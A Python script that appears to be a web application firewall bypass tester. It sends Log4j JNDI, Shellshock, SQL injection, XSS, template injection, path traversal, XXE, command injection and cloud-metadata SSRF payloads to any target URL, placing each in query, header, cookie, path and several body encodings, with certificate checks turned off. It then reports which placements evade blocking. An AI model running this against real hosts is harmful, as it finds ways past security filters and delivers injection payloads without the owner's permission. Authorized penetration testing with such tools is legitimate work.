#!/usr/bin/env python3
"""WAF body-placement bypass matrix.

The same attack signature is sent in different request locations. If a
signature is blocked in a header but passes in the body, the WAF does not
inspect that body location -> a real bypass primitive.

    waf_body_bypass.py --url https://host

Needs a WAF in front of the host. Writes results-<nonce>.json next to itself.
"""
from __future__ import annotations

import argparse
import json
import ssl
import time
import urllib.parse
import urllib.request
import uuid
from pathlib import Path

CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE
OUT = Path(__file__).parent

SIGS = {
    "log4j": "${jndi:ldap://127.0.0.1:1389/a}",
    "shellshock": "() { :; }; /bin/bash -c id",
    "sqli": "' UNION SELECT NULL,version(),user()-- -",
    "sqli-url": "%27%20UNION%20SELECT%20NULL%2Cversion%28%29--%20-",
    "sqli-double": "%2527%2520UNION%2520SELECT%2520NULL%252Cversion%2528%2529--%2520-",
    "sqli-comment": "'/**/UN/**/ION/**/SEL/**/ECT/**/NULL,version()-- -",
    "xss": "<script>alert(document.domain)</script>",
    "xss-url": "%3Cscript%3Ealert(document.domain)%3C%2Fscript%3E",
    "xss-attr": "\" onmouseover=\"alert(1)\" x=\"",
    "ssti": "{{7*7}}${7*7}<%= 7*7 %>#{7*7}",
    "lfi": "../../../../../../etc/passwd",
    "xxe": "<?xml version=\"1.0\"?><!DOCTYPE x [<!ENTITY e SYSTEM \"file:///etc/passwd\">]><x>&e;</x>",
    "cmdi": "; id # $(id) `id`",
    "ssrf": "http://169.254.169.254/latest/meta-data/",
}
BLOCK_MARKERS = ("Sorry, you have been blocked", "Attention Required", "Just a moment",
                 "Access denied", "Request blocked", "challenge-platform")


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


OPENER = urllib.request.build_opener(_NoRedirect(), urllib.request.HTTPSHandler(context=CTX))


def placement(kind: str, sig: str):
    """-> (method, url_suffix, headers, body)"""
    if kind == "query":
        return "GET", "?x=" + urllib.parse.quote(sig), {}, None
    if kind == "header":
        return "GET", "", {"X-Api-Version": sig}, None
    if kind == "cookie":
        return "GET", "", {"Cookie": f"x={sig}"}, None
    if kind == "path":
        return "GET", "/" + urllib.parse.quote(sig, safe=""), {}, None
    if kind == "body-form":
        return "POST", "", {"Content-Type": "application/x-www-form-urlencoded"}, urllib.parse.urlencode({"x": sig}).encode()
    if kind == "body-json":
        return "POST", "", {"Content-Type": "application/json"}, json.dumps({"x": sig}).encode()
    if kind == "body-text":
        return "POST", "", {"Content-Type": "text/plain"}, sig.encode()
    if kind == "body-xml":
        return "POST", "", {"Content-Type": "application/xml"}, f"<x>{sig}</x>".encode()
    if kind == "body-chunked":
        return "POST", "", {"Transfer-Encoding": "chunked"}, sig.encode()
    raise ValueError(kind)


def fetch(url: str, kind: str, sig: str, timeout: int = 20) -> dict:
    method, suffix, headers, body = placement(kind, sig)
    req = urllib.request.Request(url + suffix, data=body, headers={"User-Agent": "Mozilla/5.0", **headers}, method=method)
    t0 = time.time()
    try:
        with OPENER.open(req, timeout=timeout) as r:
            text = r.read(100000).decode("utf-8", "replace")
            return {"status": r.status, "len": len(text), "body": text[:2000], "ms": int((time.time() - t0) * 1000)}
    except urllib.error.HTTPError as e:
        text = e.read(100000).decode("utf-8", "replace")
        return {"status": e.code, "len": len(text), "body": text[:2000], "ms": int((time.time() - t0) * 1000)}
    except Exception as exc:  # noqa: BLE001
        return {"status": 0, "len": 0, "body": "", "error": type(exc).__name__, "ms": 0}


def state(resp: dict) -> str:
    if resp["status"] == 0:
        return "error"
    if any(m in resp["body"] for m in BLOCK_MARKERS):
        return "blocked"
    if resp["status"] in (403, 406, 429, 503):
        return "blocked"
    return "passed"


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", required=True)
    ap.add_argument("--delay", type=float, default=0.8)
    args = ap.parse_args()
    nonce = uuid.uuid4().hex[:8]
    results = []
    for sig_name, sig in SIGS.items():
        for kind in ("query", "header", "cookie", "path", "body-form", "body-json",
                     "body-text", "body-xml", "body-chunked"):
            resp = fetch(f"{args.url}/waf-lab-{nonce}", kind, sig)
            st = state(resp)
            results.append({"sig": sig_name, "placement": kind, "status": resp["status"], "state": st, "len": resp["len"]})
            print(f"{sig_name:12} {kind:12} {resp['status']:>3} {st}", flush=True)
            time.sleep(args.delay)
    bypass = [f"{r['sig']}@{r['placement']}" for r in results if r["state"] == "passed"]
    (OUT / f"body-results-{nonce}.json").write_text(json.dumps({"url": args.url, "results": results, "passed": bypass}, indent=1))
    print(f"passed={len(bypass)}/{len(results)} -> {', '.join(bypass)}", flush=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
